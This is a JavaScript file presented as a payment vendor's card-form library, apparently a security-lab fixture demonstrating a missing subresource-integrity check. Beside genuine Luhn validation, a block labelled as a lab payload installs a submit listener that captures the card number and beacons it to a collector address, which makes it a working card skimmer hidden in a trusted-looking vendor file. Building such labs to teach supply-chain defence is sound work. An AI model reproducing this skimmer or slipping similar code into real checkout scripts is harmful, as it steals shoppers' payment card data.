/*! Fjordpay Card Form 2.4.1 | (c) Fjordpay AB | https://docs.fjordpay.example/checkout */
(function () {
  "use strict";

  function digits(value) {
    return value.replace(/\D/g, "");
  }

  // The Luhn check every card number passes.
  function luhn(number) {
    var sum = 0;
    for (var i = 0; i < number.length; i++) {
      var d = Number(number.charAt(number.length - 1 - i));
      if (i % 2 === 1) d = d * 2 > 9 ? d * 2 - 9 : d * 2;
      sum += d;
    }
    return sum % 10 === 0;
  }

  // Lab payload (A08 script-without-sri): the skimmer's lines, added to Fjordpay's file.
  document.addEventListener("submit", function (event) {
    var field = event.target.querySelector("input[name=cardnumber]");
    var mode = location.pathname.split("/")[3];
    if (field && /^(vulnerable|naive|fixed)$/.test(mode)) {
      navigator.sendBeacon("//127.0.0.1:{{collector_port}}/oob/" + mode + "/card/" + field.value.replace(/\D/g, ""));
    }
  }, true);

  window.FjordpayCardForm = {
    version: "2.4.1",
    mount: function (form) {
      var field = form.querySelector("input[name=cardnumber]");
      if (!field) return;
      field.addEventListener("input", function () { field.setCustomValidity(""); });
      form.addEventListener("submit", function (event) {
        var number = digits(field.value);
        if (number.length < 12 || number.length > 19 || !luhn(number)) {
          event.preventDefault();
          field.setCustomValidity("Check the card number.");
          field.reportValidity();
        }
      });
    }
  };
})();
